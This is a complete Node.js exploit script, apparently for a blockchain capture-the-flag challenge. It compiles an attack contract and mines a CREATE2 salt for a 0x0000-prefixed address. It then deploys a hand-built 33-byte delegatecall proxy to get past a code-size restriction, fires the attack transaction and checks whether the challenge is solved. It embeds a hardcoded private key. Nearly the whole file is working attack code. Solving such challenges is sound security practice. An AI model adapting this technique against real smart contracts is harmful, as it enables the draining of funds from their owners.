const fs = require('fs');
const solc = require('solc');
const { ethers } = require('ethers');

const RPC = 'http://REMOTE_HOST:8500/<INSTANCE_ID>';
const PRIVKEY = '0x745bad6ee21db5e20bffb6e19a535d9997d76799710622376520d3f9188e9bb9';
const SETUP = '0x6E778Fc50f3ddEdDDAbEF1C73685d429ab986C9E';
const CREATE2_FACTORY = '0x4e59b44847b379578588920cA78FbF26c0B4956C';

function compile(target) {
  const input = {
    language: 'Solidity',
    sources: {'Exploit.sol': {content: fs.readFileSync('Exploit.sol', 'utf8')}},
    settings: {
      evmVersion: 'prague',
      optimizer: {enabled: false},
      outputSelection: {'*': {'*': ['evm.bytecode.object']}}
    }
  };
  const out = JSON.parse(solc.compile(JSON.stringify(input)));
  if (out.errors) {
    for (const e of out.errors) console.error(e.formattedMessage);
    if (out.errors.some(e => e.severity === 'error')) process.exit(1);
  }
  const bytecode = out.contracts['Exploit.sol'].AgentImplementation.evm.bytecode.object;
  return bytecode + ethers.AbiCoder.defaultAbiCoder().encode(['address'], [target]).slice(2);
}

async function main() {
  const provider = new ethers.JsonRpcProvider(RPC, undefined, {batchMaxCount: 1});
  const wallet = new ethers.Wallet(PRIVKEY, provider);
  const setup = new ethers.Contract(SETUP, [
    'function TARGET() view returns(address)',
    'function PALACE() view returns(address)',
    'function isSolved() view returns(bool)'
  ], wallet);
  const target = await setup.TARGET();
  const palace = await setup.PALACE();
  console.log({wallet: wallet.address, target, palace, solved: await setup.isSolved()});

  const initcode = '0x' + compile(target);
  const initHash = ethers.keccak256(initcode);
  let salt, impl;
  const start = Date.now();
  for (let i = 0n; ; i++) {
    salt = ethers.zeroPadValue(ethers.toBeHex(i), 32);
    impl = ethers.getCreate2Address(CREATE2_FACTORY, salt, initHash);
    if (impl.toLowerCase().startsWith('0x0000')) {
      console.log(`mined salt=${i} implementation=${impl} in ${Date.now()-start}ms`);
      break;
    }
  }

  if ((await provider.getCode(impl)) === '0x') {
    const tx = await wallet.sendTransaction({to: CREATE2_FACTORY, data: ethers.concat([salt, initcode]), gasLimit: 3000000});
    console.log('implementation deployment:', tx.hash);
    await tx.wait();
  }
  const implCode = await provider.getCode(impl);
  console.log('implementation code bytes:', (implCode.length - 2) / 2);

  // 33-byte allowed runtime. It delegates empty calldata to the implementation,
  // copies returndata, and returns it. PUSH18 embeds the 0x0000-prefixed address.
  const impl18 = impl.slice(6); // remove 0x0000
  const runtime = '0x' + '5f5f5f5f71' + impl18 + '5af4503d5f5f3e3d5ff3';
  const runtimeLen = (runtime.length - 2) / 2;
  if (runtimeLen !== 33) throw new Error(`bad runtime length ${runtimeLen}`);
  const creation = '0x6021600c60003960216000f3' + runtime.slice(2);
  const deployAgentTx = await wallet.sendTransaction({data: creation, gasLimit: 500000});
  console.log('agent deployment:', deployAgentTx.hash);
  const agentReceipt = await deployAgentTx.wait();
  const agent = agentReceipt.contractAddress;
  console.log('agent:', agent, 'runtime:', await provider.getCode(agent));

  // eth_call first: because the tiny proxy RETURNS even when its delegatecall
  // failed, this is useful for inspecting returned custom-error data.
  const simulated = await provider.call({from: wallet.address, to: agent, data: '0x', gasLimit: 5000000});
  console.log('simulation returndata:', simulated);

  const attackTx = await wallet.sendTransaction({to: agent, data: '0x', gasLimit: 5000000});
  console.log('attack:', attackTx.hash);
  const attackReceipt = await attackTx.wait();
  console.log('attack status/gas:', attackReceipt.status, attackReceipt.gasUsed.toString());
  console.log('pathOpened:', await new ethers.Contract(target, ['function pathOpened() view returns(bool)'], provider).pathOpened());
  console.log('target balance:', (await provider.getBalance(target)).toString());
  console.log('palace balance:', (await provider.getBalance(palace)).toString());
  console.log('SOLVED:', await setup.isSolved());
}

main().catch(e => { console.error(e); process.exit(1); });
